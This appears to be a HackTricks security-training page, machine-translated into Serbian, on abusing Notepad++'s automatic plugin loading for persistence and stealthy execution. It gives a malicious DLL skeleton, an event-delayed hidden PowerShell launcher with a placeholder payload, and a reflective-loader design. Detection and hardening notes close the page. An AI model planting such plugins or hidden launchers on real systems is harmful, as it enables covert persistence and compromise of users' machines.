# <span class="translation-source-anchor" id="notepad-plugin-autoload-persistence--execution"></span>Učitavanje dodataka i postojanost i izvršavanje u Notepad++-u

{{#include ../../banners/hacktricks-training.md}}

Notepad++ će pri pokretanju **automatski učitati svaku DLL datoteku dodatka pronađenu u poddirektorijumima fascikle `plugins`** . Dodavanje zlonamernog dodatka u bilo koju **upisivu instalaciju Notepad++-a** omogućava izvršavanje koda unutar `notepad++.exe` svaki put kada se uređivač pokrene, što se može zloupotrebiti za **opstanak**, prikriveno **početno izvršavanje**, ili kao **učitavač unutar procesa** ako se uređivač pokrene sa povišenim privilegijama.<sup>[[1]](#references)</sup>

Od verzije **Notepad++ 7.6+** , očekivani raspored za ručnu instalaciju je **pojedinačna podfascikla za svaki dodatak** (`plugins\<PluginName>\<PluginName>.dll`). U **prenosivom režimu** (kada se datoteka `doLocalConf.xml` nalazi pored datoteke `notepad++.exe`), celo stablo aplikacije ostaje lokalno u tom direktorijumu, pa kopirani paketi administratorskih alata često postaju lako dostupna površina za izvršavanje sa korisničkim dozvolama.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="writable-plugin-locations"></span>Upisive lokacije dodataka

- Standardna instalacija: `C:\Program Files\Notepad++\plugins\<PluginName>\<PluginName>.dll` (obično su potrebne administratorske dozvole za upisivanje).<sup>[[1]](#references)</sup>
- Upisive opcije za operatere sa niskim privilegijama:<sup>[[1]](#references)</sup>
  - Koristite **prenosivu verziju Notepad++-a** u fascikli u koju korisnik može da upisuje.
  - Kopirajte `C:\Program Files\Notepad++` na putanju kojom upravlja korisnik (npr. `%LOCALAPPDATA%\npp\`) i pokrenite `notepad++.exe` iz te fascikle.
  - Potražite **pakete administratorskih alata**, raspakovane ZIP kopije ili komplete alata službe za podršku koji već sadrže `doLocalConf.xml` i nalaze se izvan fascikle `Program Files`.
- Svaki dodatak ima svoju podfasciklu u okviru fascikle `plugins` i automatski se učitava pri pokretanju; stavke menija prikazuju se u meniju **Dodaci**.<sup>[[2]](#references)</sup>

Brza provera:

```cmd
where /r C:\ notepad++.exe 2>nul
for /d %D in ("%ProgramFiles%\Notepad++" "%ProgramFiles(x86)%\Notepad++" "%LOCALAPPDATA%\*notepad*" "%USERPROFILE%\Desktop\*notepad*") do @if exist "%~fD\plugins" echo [*] %~fD
icacls "C:\Program Files\Notepad++\plugins" 2>nul
```

## <span class="translation-source-anchor" id="plugin-load-points-execution-primitives"></span>Tačke učitavanja dodataka (mehanizmi izvršavanja)
Notepad++ očekuje određene **izvezene funkcije**. Sve se pozivaju tokom inicijalizacije, čime se otvara više tačaka za izvršavanje:<sup>[[1]](#references)</sup>
- **`DllMain`** — izvršava se odmah pri učitavanju DLL datoteke (prva tačka izvršavanja).
- **`setInfo(NppData)`** — poziva se jednom pri učitavanju da bi se prosledile Notepad++ ručke; tipično mesto za registrovanje stavki menija.
- **`getName()`** — vraća naziv dodatka koji se prikazuje u meniju.
- **`getFuncsArray(int *nbF)`** — vraća komande menija; poziva se pri pokretanju čak i kada je niz prazan.
- **`beNotified(SCNotification*)`** — prima događaje iz Notepad++-a / Scintille (korisno za odlaganje korisnih sadržaja do korisničke radnje ili događaja u uređivaču).
- **`messageProc(UINT, WPARAM, LPARAM)`** — obrađivač poruka, koristan za razmenu većih količina podataka.
- **`isUnicode()`** — oznaka kompatibilnosti koja se proverava pri učitavanju.

Većina izvezenih funkcija može se implementirati kao **prazne funkcije**; izvršavanje se može odvijati iz funkcije `DllMain` ili bilo kog od navedenih povratnih poziva tokom automatskog učitavanja.

## <span class="translation-source-anchor" id="minimal-malicious-plugin-skeleton"></span>Минимални скелет злонамерног додатка
Компилирајте DLL са очекиваним извозима и поставите га у `plugins\\MyNewPlugin\\MyNewPlugin.dll` у фасциклу Notepad++-а у коју може да се уписује:<sup>[[1]](#references)</sup>

```c
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID) { if (r == DLL_PROCESS_ATTACH) MessageBox(NULL, TEXT("Hello from Notepad++"), TEXT("MyNewPlugin"), MB_OK); return TRUE; }
extern "C" __declspec(dllexport) void setInfo(NppData) {}
extern "C" __declspec(dllexport) const TCHAR *getName() { return TEXT("MyNewPlugin"); }
extern "C" __declspec(dllexport) FuncItem *getFuncsArray(int *nbF) { *nbF = 0; return NULL; }
extern "C" __declspec(dllexport) void beNotified(SCNotification *) {}
extern "C" __declspec(dllexport) LRESULT messageProc(UINT, WPARAM, LPARAM) { return TRUE; }
extern "C" __declspec(dllexport) BOOL isUnicode() { return TRUE; }
```

1. Изградите DLL (Visual Studio/MinGW).
2. Направите потфасциклу додатка у оквиру `plugins` и у њу копирајте DLL.
3. Поново покрените Notepad++; DLL се учитава аутоматски, чиме се извршавају `DllMain` и накнадни повратни позиви.

## <span class="translation-source-anchor" id="low-noise-trigger-pattern-via-benotified"></span>Образац окидања са малим нивоом буке преко `beNotified`
Из разлога OPSEC-а, многи корисни терети **не** би требало да се покрећу из `DllMain`. Мање упадљив образац је да се додатак учита без проблема, а затим изврши тек након реалистичног догађаја у уређивачу, као што су **завршетак покретања**, **активирање бафера** или **први откуцани знак**.

```c
static bool fired = false;
extern "C" __declspec(dllexport) void beNotified(SCNotification *n) {
  if (fired) return;
  if (n->nmhdr.code == NPPN_READY ||
      n->nmhdr.code == NPPN_BUFFERACTIVATED ||
      n->nmhdr.code == SCN_CHARADDED) {
    fired = true;
    WinExec("powershell -w hidden -nop -c <payload>", SW_HIDE);
  }
}
```

Ово се боље поклапа са јавним офанзивним истраживањима него бучни сигнал из `DllMain`: DLL се и даље аутоматски учитава при покретању, али се злонамерна радња одлаже док Notepad++ не почне да делује као да се заиста користи.

## <span class="translation-source-anchor" id="using-the-plugin-config-directory-as-secondary-storage"></span>Коришћење директоријума за конфигурацију додатака као секундарног складишта
Notepad++ излаже `NPPM_GETPLUGINSCONFIGDIR`, који враћа **директоријум за конфигурацију додатака тренутног корисника**.<sup>[[3]](#references)</sup> Злонамерни додатак то може да искористи како би DLL на диску остао минималан, док се шифрована конфигурација чува, привремено постављени корисни терети или датотеке са задацима чувају на путањи која се уклапа у уобичајено стање додатака.

```c
wchar_t cfg[MAX_PATH] = {0};
SendMessage(nppData._nppHandle, NPPM_GETPLUGINSCONFIGDIR, MAX_PATH, (LPARAM)cfg);
// Example result: %AppData%\Notepad++\plugins\config
```

Са оперативне тачке гледишта, ово је корисно када желите:
- мали DLL за почетно покретање који се аутоматски учитава;
- задавање задатака по кориснику без поновног мењања главне бинарне датотеке додатка;
- да раздвојите **окидач за аутоматско учитавање** од опсежније друге фазе.

## <span class="translation-source-anchor" id="reflective-loader-plugin-pattern"></span>Образац додатка са рефлексивним учитавачем
Оружани додатак може да претвори Notepad++ у **рефлексивни DLL учитавач**:<sup>[[1]](#references)</sup>
- Прикажите минимални кориснички интерфејс или ставку менија (нпр. „LoadDLL“).
- Прихватите **путању до датотеке** или **URL** за преузимање DLL-а са корисним теретом.
- Рефлексивно мапирајте DLL у тренутни процес и позовите извезену улазну тачку (нпр. функцију учитавача у преузетом DLL-у).
- Предност: поново користи наизглед безопасан GUI процес уместо покретања новог учитавача; корисни терет наслеђује ниво интегритета процеса `notepad++.exe` (укључујући контексте са повишеним привилегијама).
- Компромиси: упадљиво је уписивање **непотписаног DLL-а додатка** на диск; практична варијанта је да се додатак који се аутоматски учитава користи само као стуб, а да се прави имплант чува шифрован и припремљен негде другде.

## <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Напомене о откривању и ојачавању безбедности
- Blokirajte ili nadgledajte **upisivanje u direktorijume dodataka za Notepad++** (uključujući prenosive kopije u korisničkim profilima); omogućite kontrolisani pristup fasciklama ili dozvoljavanje aplikacija.
- Upozoravajte na **nove nepotpisane DLL datoteke** u okviru `plugins`, izmene u prenosivim instalacijama Notepad++-a i neuobičajene **podređene procese/mrežne aktivnosti** koje potiču od `notepad++.exe`.
- Napravite osnovni popis legitimnih dodataka i istražite svaku novu DLL datoteku koja izlaže uobičajeni interfejs dodataka za Notepad++, ali i pokreće komandne interpretere, PowerShell ili mrežne signale.
- Dozvolite instaliranje dodataka samo putem **administratora dodataka** i ograničite pokretanje prenosivih kopija sa nepouzdanih lokacija.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [TrustedSec - Dodaci za Notepad++: dodatak i korisni teret](https://trustedsec.com/blog/notepad-plugins-plug-and-payload)
- [2] [Korisničko uputstvo za Notepad++ - Dodaci](https://npp-user-manual.org/docs/plugins/)
- [3] [Korisničko uputstvo za Notepad++ - Komunikacija dodataka](https://npp-user-manual.org/docs/plugin-communication/)

{{#include ../../banners/hacktricks-training.md}}
